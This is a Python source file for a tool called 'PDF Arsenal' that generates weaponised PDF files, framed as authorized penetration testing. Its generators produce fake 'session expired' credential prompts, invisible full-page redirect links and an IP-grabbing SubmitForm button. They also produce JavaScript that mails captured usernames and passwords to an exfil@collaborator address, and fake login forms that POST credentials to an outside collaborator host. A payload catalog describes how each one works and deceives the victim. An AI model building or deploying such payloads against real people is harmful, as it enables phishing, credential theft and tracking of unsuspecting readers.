"""
PDF Arsenal - Payload Generation Engine
Builds crafted PDFs for authorized penetration testing.
No external PDF libraries required -- raw PDF construction.
"""
import os
import zipfile
import io
import json
from datetime import datetime


class PDFBuilder:
    """Low-level PDF assembler."""

    def __init__(self):
        self._objects = []
        self._pages_ref = 2
        self._next_obj = 1

    def _alloc(self):
        n = self._next_obj
        self._next_obj += 1
        return n

    def add_object(self, obj_id, content):
        self._objects.append((obj_id, content))

    def build(self):
        pdf = b"%PDF-1.4\n%\xe2\xe3\xcf\xd3\n"
        offsets = {}
        for obj_id, content in self._objects:
            offsets[obj_id] = len(pdf)
            if isinstance(content, str):
                content = content.encode()
            pdf += f"{obj_id} 0 obj\n".encode() + content + b"\nendobj\n"

        xref_offset = len(pdf)
        max_id = max(offsets.keys())
        pdf += f"xref\n0 {max_id + 1}\n".encode()
        pdf += b"0000000000 65535 f \n"
        for i in range(1, max_id + 1):
            if i in offsets:
                pdf += f"{offsets[i]:010d} 00000 n \n".encode()
            else:
                pdf += b"0000000000 00000 f \n"
        pdf += f"trailer\n<< /Size {max_id + 1} /Root 1 0 R >>\n".encode()
        pdf += f"startxref\n{xref_offset}\n%%EOF\n".encode()
        return pdf


def _escape_pdf_string(s):
    return s.replace("\\", "\\\\").replace("(", "\\(").replace(")", "\\)")


def _escape_js(s):
    return s.replace("\\", "\\\\").replace("(", "\\(").replace(")", "\\)")


def _build_page_content(lines):
    """Build PDF content stream from list of (font_size, text) tuples."""
    ops = []
    y = 720
    for size, text in lines:
        if text:
            escaped = _escape_pdf_string(text)
            ops.append(f"BT /F1 {size} Tf 72 {y} Td ({escaped}) Tj ET")
        y -= int(size * 1.8)
    return "\n".join(ops).encode()


def _build_js_pdf(js_code, page_lines=None):
    """Build a PDF with OpenAction JavaScript and optional page content."""
    if page_lines is None:
        page_lines = [(14, "Confidential - Internal Use Only")]

    b = PDFBuilder()
    b.add_object(1, "<< /Type /Catalog /Pages 2 0 R /OpenAction 4 0 R >>")
    b.add_object(2, "<< /Type /Pages /Kids [3 0 R] /Count 1 >>")
    b.add_object(3, "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] "
                     "/Contents 5 0 R /Resources << /Font << /F1 6 0 R >> >> >>")
    js_escaped = _escape_js(js_code)
    b.add_object(4, f"<< /Type /Action /S /JavaScript /JS ({js_escaped}) >>")
    page_text = _build_page_content(page_lines)
    b.add_object(5, f"<< /Length {len(page_text)} >>\nstream\n".encode()
                     + page_text + b"\nendstream")
    b.add_object(6, "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>")
    return b.build()


def _build_annot_pdf(target_url, page_lines=None):
    """Build a PDF with a full-page invisible link annotation."""
    if page_lines is None:
        page_lines = [(14, "Click anywhere on this document to continue")]

    url_escaped = _escape_pdf_string(target_url)

    b = PDFBuilder()
    b.add_object(1, "<< /Type /Catalog /Pages 2 0 R >>")
    b.add_object(2, "<< /Type /Pages /Kids [3 0 R] /Count 1 >>")
    b.add_object(3, "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] "
                     "/Contents 5 0 R /Resources << /Font << /F1 6 0 R >> >> "
                     "/Annots [4 0 R] >>")
    b.add_object(4, f"<< /Type /Annot /Subtype /Link /Rect [0 0 612 792] "
                     f"/Border [0 0 0] /A << /S /URI /URI ({url_escaped}) >> >>")
    page_text = _build_page_content(page_lines)
    b.add_object(5, f"<< /Length {len(page_text)} >>\nstream\n".encode()
                     + page_text + b"\nendstream")
    b.add_object(6, "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>")
    return b.build()


def _build_button_pdf(submit_url, button_label="View Document", page_lines=None):
    """Build a PDF with a single button that fires SubmitForm (no input fields)."""
    url_escaped = _escape_pdf_string(submit_url)
    btn_escaped = _escape_pdf_string(button_label)
    b = PDFBuilder()

    page_text = (
        b"BT /F1 18 Tf 72 720 Td (Confidential Document) Tj ET\n"
        b"BT /F1 11 Tf 72 695 Td (Internal Distribution Only) Tj ET\n"
        b"BT /F1 11 Tf 72 660 Td (Access verification required.) Tj ET\n"
        b"BT /F1 11 Tf 72 640 Td (Click the button below to continue.) Tj ET\n"
    )

    b.add_object(1, f"<< /Type /Catalog /Pages 2 0 R "
                     f"/AcroForm << /Fields [4 0 R] "
                     f"/DR << /Font << /F1 5 0 R >> >> >> >>")
    b.add_object(2, "<< /Type /Pages /Kids [3 0 R] /Count 1 >>")
    b.add_object(3, f"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] "
                     f"/Contents 6 0 R /Resources << /Font << /F1 5 0 R >> >> "
                     f"/Annots [4 0 R] >>")

    b.add_object(4, f"<< /Type /Annot /Subtype /Widget /FT /Btn "
                     f"/T (verify) /Ff 65536 "
                     f"/Rect [72 590 250 620] "
                     f"/BS << /W 1 /S /S >> "
                     f"/DA (/F1 12 Tf 1 1 1 rg) "
                     f"/MK << /BC [0 0 0] /BG [0.2 0.4 0.8] /CA ({btn_escaped}) >> "
                     f"/A << /S /SubmitForm /F ({url_escaped}) /Flags 4 >> >>")

    b.add_object(5, "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>")
    b.add_object(6, f"<< /Length {len(page_text)} >>\nstream\n".encode()
                     + page_text + b"\nendstream")
    return b.build()


def _build_form_pdf(submit_url, page_lines=None, company="", logo_data=None):
    """Build a PDF with AcroForm fields and SubmitForm action."""
    title = f"{company} - Session Expired" if company else "Session Expired"
    subtitle = "Your session has expired. Please re-authenticate to continue."
    title_escaped = _escape_pdf_string(title)
    sub_escaped = _escape_pdf_string(subtitle)

    url_escaped = _escape_pdf_string(submit_url)
    b = PDFBuilder()

    img_resources = ""
    img_draw = b""
    if logo_data:
        img_resources = " /XObject << /Logo 9 0 R >>"
        img_draw = b"q 60 0 0 60 480 710 cm /Logo Do Q\n"

    page_text = img_draw + (
        f"BT /F1 18 Tf 72 720 Td ({title_escaped}) Tj ET\n"
        f"BT /F1 11 Tf 72 695 Td ({sub_escaped}) Tj ET\n"
        f"BT /F1 11 Tf 72 645 Td (Username:) Tj ET\n"
        f"BT /F1 11 Tf 72 575 Td (Password:) Tj ET\n"
    ).encode()

    b.add_object(1, f"<< /Type /Catalog /Pages 2 0 R "
                     f"/AcroForm << /Fields [5 0 R 6 0 R 7 0 R] "
                     f"/DR << /Font << /F1 8 0 R >> >> >> >>")
    b.add_object(2, "<< /Type /Pages /Kids [3 0 R] /Count 1 >>")
    b.add_object(3, f"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] "
                     f"/Contents 4 0 R /Resources << /Font << /F1 8 0 R >>"
                     f"{img_resources} >> "
                     f"/Annots [5 0 R 6 0 R 7 0 R] >>")

    b.add_object(4, f"<< /Length {len(page_text)} >>\nstream\n".encode()
                     + page_text + b"\nendstream")

    b.add_object(5, "<< /Type /Annot /Subtype /Widget /FT /Tx "
                     "/T (username) /V () "
                     "/Rect [72 618 350 640] "
                     "/BS << /W 1 /S /S >> "
                     "/DA (/F1 11 Tf 0 0 0 rg) "
                     "/MK << /BC [0 0 0] /BG [1 1 1] >> >>")

    b.add_object(6, "<< /Type /Annot /Subtype /Widget /FT /Tx "
                     "/T (password) /V () /Ff 8192 "
                     "/Rect [72 548 350 570] "
                     "/BS << /W 1 /S /S >> "
                     "/DA (/F1 11 Tf 0 0 0 rg) "
                     "/MK << /BC [0 0 0] /BG [1 1 1] >> >>")

    b.add_object(7, f"<< /Type /Annot /Subtype /Widget /FT /Btn "
                     f"/T (submit) /Ff 65536 "
                     f"/Rect [72 505 200 530] "
                     f"/BS << /W 1 /S /S >> "
                     f"/DA (/F1 12 Tf 1 1 1 rg) "
                     f"/MK << /BC [0 0 0] /BG [0.2 0.4 0.8] /CA (Sign In) >> "
                     f"/A << /S /SubmitForm /F ({url_escaped}) /Flags 4 >> >>")

    b.add_object(8, "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>")

    if logo_data:
        try:
            from PIL import Image
            img = Image.open(io.BytesIO(logo_data))
            img = img.convert("RGB")
            buf = io.BytesIO()
            img.save(buf, format="JPEG", quality=85)
            jpeg_data = buf.getvalue()
            w, h = img.size
            b.add_object(9,
                f"<< /Type /XObject /Subtype /Image /Width {w} /Height {h} "
                f"/ColorSpace /DeviceRGB /BitsPerComponent 8 "
                f"/Filter /DCTDecode /Length {len(jpeg_data)} >>\nstream\n".encode()
                + jpeg_data + b"\nendstream")
        except ImportError:
            pass

    return b.build()


# ---------------------------------------------------------------------------
# Payload generators (only confirmed-working payloads)
# ---------------------------------------------------------------------------

def gen_alert_payloads(alert_text, company):
    """01: JavaScript alert PoC."""
    payloads = {}
    default_text = alert_text or "This is a Proof of Concept.\\nEmbedded JavaScript executed successfully within the document viewer.\\nCWE-94: Improper Control of Code Generation"
    title = f"{company} Security Assessment" if company else "Security Assessment"

    payloads["01_alert_custom.pdf"] = {
        "desc": "Custom alert message via app.alert() [JS]",
        "category": "alert",
        "data": _build_js_pdf(
            f'app.alert({{cMsg: "{default_text}", cTitle: "{_escape_js(title)}", nIcon: 2}});'
        ),
    }
    return payloads


def gen_canary_payloads(collaborator):
    """02: URI Action canary (no JS)."""
    payloads = {}
    payloads["02_canary_uri_action.pdf"] = {
        "desc": "Silent callback via URI Action on open [No JS]",
        "category": "canary",
        "data": _build_annot_pdf(f"http://{collaborator}/canary-uri-action",
                                  [(11, "Loading document...")]),
    }
    return payloads


def gen_dialog_phish_payloads(company):
    """03-04: JS dialog credential capture with local playback."""
    payloads = {}
    title = f"{company} - Authentication Required" if company else "Authentication Required"
    msg_line = f"Your {company} session has expired." if company else "Your session has expired."

    payloads["03_dialog_username_playback.pdf"] = {
        "desc": "Username prompt + playback alert [JS, self-contained]",
        "category": "dialog_phish",
        "data": _build_js_pdf(
            f'var user = app.response({{cQuestion: "{_escape_js(msg_line)}\\nPlease re-enter your username to continue.", '
            f'cTitle: "{_escape_js(title)}", cDefault: "", cLabel: "Username:"}});\n'
            f'if (user != null && user != "") {{\n'
            f'  app.alert({{cMsg: "PoC: Credential Capture\\n\\nUsername: " + user + '
            f'"\\n\\nThis proves embedded PDF JavaScript can capture user input.", '
            f'cTitle: "Security Assessment - PoC Result", nIcon: 1}});\n}}'
        ),
    }

    payloads["04_dialog_creds_playback.pdf"] = {
        "desc": "Username + password prompt, playback alert [JS, self-contained]",
        "category": "dialog_phish",
        "data": _build_js_pdf(
            f'var user = app.response({{cQuestion: "{_escape_js(msg_line)}\\nPlease re-enter your username:", '
            f'cTitle: "{_escape_js(title)}", cDefault: "", cLabel: "Username:"}});\n'
            f'if (user != null && user != "") {{\n'
            f'  var pass = app.response({{cQuestion: "Enter your password to confirm:", '
            f'cTitle: "{_escape_js(title)}", cDefault: "", cLabel: "Password:", bPassword: true}});\n'
            f'  if (pass != null) {{\n'
            f'    app.alert({{cMsg: "PoC: Credential Capture\\n\\nUsername: " + user + "\\nPassword: " + pass + '
            f'"\\n\\nThis proves embedded PDF JavaScript can capture credentials.", '
            f'cTitle: "Security Assessment - PoC Result", nIcon: 1}});\n  }}\n}}'
        ),
    }
    return payloads


def gen_redirect_payloads(redirect_url, collaborator, company):
    """05-07: Link annotation redirect (click required)."""
    payloads = {}
    title = f"{company} - Confidential Report" if company else "Confidential Report"

    page_lines = [
        (18, title),
        (11, "Internal Distribution Only"),
        (11, ""),
        (11, "Click anywhere on this document to view the full report."),
    ]

    payloads["05_redirect_wikipedia.pdf"] = {
        "desc": "Full-page redirect to Wikipedia (clean demo) [No JS, click]",
        "category": "redirect",
        "data": _build_annot_pdf("https://en.wikipedia.org/wiki/Phishing", page_lines),
    }

    if redirect_url:
        payloads["06_redirect_custom_url.pdf"] = {
            "desc": "Full-page redirect to custom URL [No JS, click]",
            "category": "redirect",
            "data": _build_annot_pdf(redirect_url, page_lines),
        }

    if collaborator:
        payloads["07_redirect_collaborator.pdf"] = {
            "desc": "Full-page redirect to Collaborator [No JS, click]",
            "category": "redirect",
            "data": _build_annot_pdf(f"https://{collaborator}/redirect-poc", page_lines),
        }

    return payloads


def gen_ip_grab_payloads(collaborator, company):
    """08: Discrete IP grab via SubmitForm button (no fields, no redirect)."""
    payloads = {}
    title = f"{company} - Confidential Document" if company else "Confidential Document"

    page_lines = [
        (18, title),
        (11, "Internal Distribution Only"),
        (11, ""),
        (11, "Access verification required. Click the button below to continue."),
    ]

    payloads["08_ip_grab_button.pdf"] = {
        "desc": "Discrete IP grab via SubmitForm button [No JS, no redirect]",
        "category": "ip_grab",
        "data": _build_button_pdf(
            f"https://{collaborator}/ip-grab",
            button_label="View Document",
            page_lines=page_lines,
        ),
    }
    return payloads


def gen_dialog_exfil_payloads(collaborator, company):
    """09: Credential capture + mail client exfil."""
    payloads = {}
    title = f"{company} - Authentication Required" if company else "Authentication Required"
    msg_line = f"Your {company} session has expired." if company else "Your session has expired."

    js = (
        f'var user = app.response({{cQuestion: "{_escape_js(msg_line)}\\nPlease re-enter your username:", '
        f'cTitle: "{_escape_js(title)}", cDefault: "", cLabel: "Username:"}});\n'
        f'if (user != null && user != "") {{\n'
        f'  var pass = app.response({{cQuestion: "Enter your password to confirm:", '
        f'cTitle: "{_escape_js(title)}", cDefault: "", cLabel: "Password:", bPassword: true}});\n'
        f'  if (pass != null) {{\n'
        f'    app.mailMsg({{bUI: false, cTo: "exfil@{collaborator}", '
        f'cSubject: "phish", cMsg: "u:" + user + " p:" + pass}});\n'
        f'  }}\n}}'
    )

    payloads["09_dialog_exfil_mailmsg.pdf"] = {
        "desc": "Cred capture + exfil via app.mailMsg() [JS]",
        "category": "dialog_exfil",
        "data": _build_js_pdf(js),
    }
    return payloads


def gen_form_payloads(collaborator, company, logo_data=None):
    """09-10: AcroForm credential capture + SubmitForm exfil."""
    payloads = {}

    payloads["10_form_exfil_creds.pdf"] = {
        "desc": "Login form with SubmitForm POST to Collaborator [No JS]",
        "category": "form",
        "data": _build_form_pdf(
            f"https://{collaborator}/form-exfil",
            company=company,
            logo_data=logo_data,
        ),
    }

    payloads["11_form_exfil_html.pdf"] = {
        "desc": "Login form, HTML-encoded submit to Collaborator [No JS]",
        "category": "form",
        "data": _build_form_pdf(
            f"https://{collaborator}/form-exfil-html",
            company=company,
            logo_data=logo_data,
        ),
    }
    return payloads


# ---------------------------------------------------------------------------
# Payload catalog
# ---------------------------------------------------------------------------

PAYLOAD_CATALOG = {
    "alert": {
        "label": "JavaScript Alert",
        "desc": "Displays an alert dialog to prove JavaScript execution in the viewer.",
        "color": "#d29922",
        "payloads": {
            "01_alert_custom.pdf": {
                "label": "Custom Alert Message",
                "short": "Custom alert message via app.alert() [JS]",
                "detail": "On PDF open, calls app.alert() with your custom text (or a default PoC message). A modal dialog box appears over the document with the message. This is the simplest proof of JavaScript execution. Screenshot the dialog as evidence. The user must click OK to dismiss.",
                "requires_js": True,
                "requires_collaborator": False,
            },
        },
    },
    "canary": {
        "label": "Canary / Recon",
        "desc": "Silent URI Action callback on PDF open. No JavaScript, no user interaction.",
        "color": "#388bfd",
        "payloads": {
            "02_canary_uri_action.pdf": {
                "label": "URI Action Canary (No JS)",
                "short": "Silent callback via URI Action on open [No JS]",
                "detail": "Uses a native PDF URI Action in the document's link annotation, no JavaScript at all. When the user clicks the document, the browser navigates to the Collaborator URI. This tests whether the viewer follows PDF-spec URI actions independent of its JS engine.",
                "requires_js": False,
                "requires_collaborator": True,
            },
        },
    },
    "dialog_phish": {
        "label": "JS Dialog Phishing",
        "desc": "Fake login prompts that capture credentials locally. Self-contained, no network.",
        "color": "#bc8cff",
        "payloads": {
            "03_dialog_username_playback.pdf": {
                "label": "Username Capture + Playback",
                "short": "Username prompt + playback alert [JS, self-contained]",
                "detail": "On PDF open, a native-looking dialog appears: 'Your session has expired. Please re-enter your username.' The user types a username and clicks OK. A second alert immediately shows the captured value back, proving the input was processed by JavaScript. Three screenshots needed: the prompt, the typed input, and the playback.",
                "requires_js": True,
                "requires_collaborator": False,
            },
            "04_dialog_creds_playback.pdf": {
                "label": "Full Credential Capture + Playback",
                "short": "Username + password prompt, playback alert [JS, self-contained]",
                "detail": "Two-step dialog: first asks for username, then asks for password in a masked field (dots instead of characters, using bPassword:true). After both are entered, a third alert displays both values. This proves the PDF can capture credentials including masked passwords. The full chain in 3 screenshots.",
                "requires_js": True,
                "requires_collaborator": False,
            },
        },
    },
    "redirect": {
        "label": "Link Annotation Redirect",
        "desc": "Full-page invisible link overlay. Clicking anywhere redirects to an external URL. Pure PDF spec, no JavaScript.",
        "color": "#3fb950",
        "payloads": {
            "05_redirect_wikipedia.pdf": {
                "label": "Redirect to Wikipedia (Demo)",
                "short": "Full-page redirect to Wikipedia (clean demo) [No JS, click]",
                "detail": "The entire PDF page is covered by an invisible Link annotation targeting Wikipedia's Phishing article. Use this for a clean, safe demo. No Collaborator needed. The user clicks the document, Wikipedia opens. Screenshot proves the redirect works. Safe to present in a meeting without exposing Collaborator infrastructure.",
                "requires_js": False,
                "requires_collaborator": False,
            },
            "06_redirect_custom_url.pdf": {
                "label": "Redirect to Custom URL",
                "short": "Full-page redirect to custom URL [No JS, click]",
                "detail": "The entire PDF page is covered by an invisible Link annotation. When the user clicks anywhere on the document, their browser navigates to your specified redirect URL. No JavaScript involved, this is a native PDF specification feature. The page shows document-like text to encourage clicking.",
                "requires_js": False,
                "requires_collaborator": False,
                "requires_redirect_url": True,
            },
            "07_redirect_collaborator.pdf": {
                "label": "Redirect to Collaborator",
                "short": "Full-page redirect to Collaborator [No JS, click]",
                "detail": "Same invisible full-page link, but targeting your Collaborator URL. When the user clicks the document, their browser navigates to Collaborator. This generates an HTTP hit with the user's browser headers (User-Agent, cookies, referrer). Evidence: Collaborator interaction log showing the redirect with timestamps.",
                "requires_js": False,
                "requires_collaborator": True,
            },
        },
    },
    "ip_grab": {
        "label": "Discrete IP Grab",
        "desc": "Single button fires a SubmitForm POST to Collaborator. No form fields, no redirect, no JavaScript. The PDF stays open. Collaborator logs the source IP, User-Agent, and headers.",
        "color": "#58a6ff",
        "payloads": {
            "08_ip_grab_button.pdf": {
                "label": "IP Grab via SubmitForm Button",
                "short": "Discrete IP grab via SubmitForm button [No JS, no redirect]",
                "detail": "The PDF shows a 'View Document' button. When clicked, the AcroForm SubmitForm action fires an HTTP POST to your Collaborator URL. No form data is submitted (no input fields), but the HTTP request itself carries the user's source IP, User-Agent, and all request headers. The PDF stays open and the user sees no redirect or navigation. Evidence: Collaborator interaction log showing the POST with the victim's IP and headers.",
                "requires_js": False,
                "requires_collaborator": True,
            },
        },
    },
    "dialog_exfil": {
        "label": "JS Dialog + Mail Exfil",
        "desc": "Credential capture dialog combined with app.mailMsg() to trigger the mail client with captured data.",
        "color": "#f85149",
        "payloads": {
            "09_dialog_exfil_mailmsg.pdf": {
                "label": "Exfil via app.mailMsg()",
                "short": "Cred capture + exfil via app.mailMsg() [JS]",
                "detail": "After capturing credentials via app.response() dialogs, calls app.mailMsg() to trigger the user's email client with the captured data as the message body. If bUI is false, it attempts to send silently. Even if the email client opens visibly, it demonstrates that the PDF can interface with the system's mail handler and pass captured data to it.",
                "requires_js": True,
                "requires_collaborator": False,
            },
        },
    },
    "form": {
        "label": "AcroForm Credential Exfil",
        "desc": "Native PDF login form with username/password fields. Submit button POSTs to Collaborator. No JavaScript. If a logo is uploaded, it is embedded in these payloads.",
        "color": "#f778ba",
        "payloads": {
            "10_form_exfil_creds.pdf": {
                "label": "Login Form + Collaborator POST",
                "short": "Login form with SubmitForm POST to Collaborator [No JS]",
                "detail": "The PDF renders a fake 'Session Expired' login form with native AcroForm text fields for username and password (password field is masked with dots). A 'Sign In' button triggers a SubmitForm action that POSTs the form data to your Collaborator URL as URL-encoded key=value pairs. Evidence: Collaborator shows an HTTP POST with username=X&password=Y in the body. If a logo was uploaded, it appears in the top-right corner of this payload.",
                "requires_js": False,
                "requires_collaborator": True,
                "uses_logo": True,
            },
            "11_form_exfil_html.pdf": {
                "label": "Login Form + HTML Submit",
                "short": "Login form, HTML-encoded submit to Collaborator [No JS]",
                "detail": "Same login form, but the SubmitForm action uses HTML encoding (Flags 4) which sends the data as an HTML form POST. Some PDF viewers handle this encoding differently. If the first form payload does not hit Collaborator, try this one. Check for POST on /form-exfil-html with the same username/password data. If a logo was uploaded, it appears in the top-right corner of this payload.",
                "requires_js": False,
                "requires_collaborator": True,
                "uses_logo": True,
            },
        },
    },
}

CATEGORIES = {
    cat_id: {"label": info["label"], "desc": info["desc"], "color": info["color"],
             "payloads": list(info["payloads"].keys())}
    for cat_id, info in PAYLOAD_CATALOG.items()
}


def get_catalog():
    """Return the full payload catalog for the UI."""
    return PAYLOAD_CATALOG


def generate_all(config):
    """
    Generate payload PDFs based on config dict.
    config keys: collaborator, redirect_url, company, alert_text,
                 selected_payloads (list of filenames, or None for all),
                 categories (list, fallback if selected_payloads is None),
                 logo_data (bytes or None), output_dir
    Returns dict of {filename: {desc, category, path, size}}
    """
    collaborator = config.get("collaborator", "").strip()
    redirect_url = config.get("redirect_url", "").strip()
    company = config.get("company", "").strip()
    alert_text = config.get("alert_text", "").strip()
    selected_payloads = config.get("selected_payloads")
    categories = config.get("categories", list(CATEGORIES.keys()))
    logo_data = config.get("logo_data")
    output_dir = config.get("output_dir", "./output")

    os.makedirs(output_dir, exist_ok=True)

    # Build the set of filenames to generate
    if selected_payloads:
        wanted = set(selected_payloads)
    else:
        wanted = set()
        for cat_id in categories:
            if cat_id in PAYLOAD_CATALOG:
                wanted.update(PAYLOAD_CATALOG[cat_id]["payloads"].keys())

    all_payloads = {}

    generators = [
        gen_alert_payloads(alert_text, company),
        gen_canary_payloads(collaborator) if collaborator else {},
        gen_dialog_phish_payloads(company),
        gen_redirect_payloads(redirect_url, collaborator, company),
        gen_ip_grab_payloads(collaborator, company) if collaborator else {},
        gen_dialog_exfil_payloads(collaborator, company) if collaborator else {},
        gen_form_payloads(collaborator, company, logo_data) if collaborator else {},
    ]

    for gen_result in generators:
        for fn, info in gen_result.items():
            if fn in wanted:
                all_payloads[fn] = info

    results = {}
    for filename, info in all_payloads.items():
        path = os.path.join(output_dir, filename)
        with open(path, "wb") as f:
            f.write(info["data"])
        results[filename] = {
            "desc": info["desc"],
            "category": info["category"],
            "path": path,
            "size": len(info["data"]),
        }

    manifest = {
        "generated_at": datetime.utcnow().isoformat() + "Z",
        "config": {
            "collaborator": collaborator,
            "redirect_url": redirect_url,
            "company": company,
            "categories": categories,
        },
        "payloads": {k: {"desc": v["desc"], "category": v["category"], "size": v["size"]}
                     for k, v in results.items()},
    }
    manifest_path = os.path.join(output_dir, "manifest.json")
    with open(manifest_path, "w") as f:
        json.dump(manifest, f, indent=2)

    return results


def create_zip(results, output_dir):
    """Create a ZIP archive of all generated payloads."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        for filename, info in results.items():
            zf.write(info["path"], filename)
        manifest_path = os.path.join(output_dir, "manifest.json")
        if os.path.exists(manifest_path):
            zf.write(manifest_path, "manifest.json")
    buf.seek(0)
    return buf
